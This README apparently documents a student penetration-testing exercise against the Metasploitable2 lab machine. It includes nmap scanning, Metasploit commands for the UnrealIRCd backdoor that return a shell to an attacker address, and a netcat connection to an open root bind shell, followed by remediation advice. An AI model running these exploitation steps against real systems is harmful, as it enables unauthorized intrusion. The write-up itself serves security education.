# Cyart-VAPT-team
#  VAPT Project – Metasploitable2

##  Project Overview

This project demonstrates a complete **Vulnerability Assessment and Penetration Testing (VAPT)** cycle performed on a vulnerable machine (Metasploitable2). The objective is to identify security weaknesses, exploit them, and provide remediation strategies.

---

## Objectives

* Perform reconnaissance (OSINT)
* Identify open ports and services
* Analyze vulnerabilities
* Exploit system weaknesses
* Gain unauthorized access (ethical lab)
* Document findings and solutions

---

##  Tools Used

* Nmap (Network Scanning)
* Metasploit Framework (Exploitation)
* Netcat (Shell access)
* Shodan (OSINT)
* Maltego (Information gathering)

---

##  Target Information

* **Target Machine:** Metasploitable2
* **Target IP:** 192.168.100.30
* **Attacker Machine:** Kali Linux

---

##  Reconnaissance (OSINT)

Performed using Shodan and Maltego:

* Identified exposed services
* Mapped attack surface
* Gathered initial target data

---

##  Scanning Phase

### Command Used:

```bash
nmap -sV 192.168.100.30
```

### Key Open Ports:

* 21 (FTP – vsftpd 2.3.4)
* 22 (SSH)
* 23 (Telnet)
* 80 (HTTP – Apache)
* 139/445 (SMB)
* 6667 (IRC)
* 8180 (Tomcat)
* 1524 (Bind Shell)

---

##  Vulnerabilities Identified

| ID  | Vulnerability               | Severity |
| --- | --------------------------- | -------- |
| 001 | FTP Backdoor (vsftpd 2.3.4) | Critical |
| 002 | Open Bind Shell             | Critical |
| 003 | Samba Vulnerability         | High     |
| 004 | Weak Tomcat Credentials     | High     |

---

##  Exploitation

###  UnrealIRCd Backdoor

```bash
msfconsole
use exploit/unix/irc/unreal_ircd_3281_backdoor
set RHOSTS 192.168.100.30
set LHOST 192.168.100.10
run
```

✔ Shell access obtained

---

###  Bind Shell Access (Direct Root)

```bash
nc 192.168.100.30 1524
```

Root access gained instantly

---

###  Tomcat Exploit (Attempted)

* Module: tomcat_mgr_upload
* Result: Partial success (configuration issue)

---

##  Post Exploitation

Commands:

```bash
whoami
uname -a
```

 Full system control confirmed

---

##  Impact

* Full system compromise
* Unauthorized root access
* High risk of data breach
* Multiple vulnerable services exposed

---

##  Remediation

* Disable unused services
* Update outdated software
* Use strong passwords
* Close unnecessary ports
* Apply firewall rules
* Regular security audits

---

##  Conclusion

The system is highly vulnerable and can be easily compromised. Proper security controls must be implemented to protect against real-world attacks.

---

##  Disclaimer

This project is performed in a **controlled lab environment** for educational purposes only. Do not attempt these techniques on unauthorized systems.



---
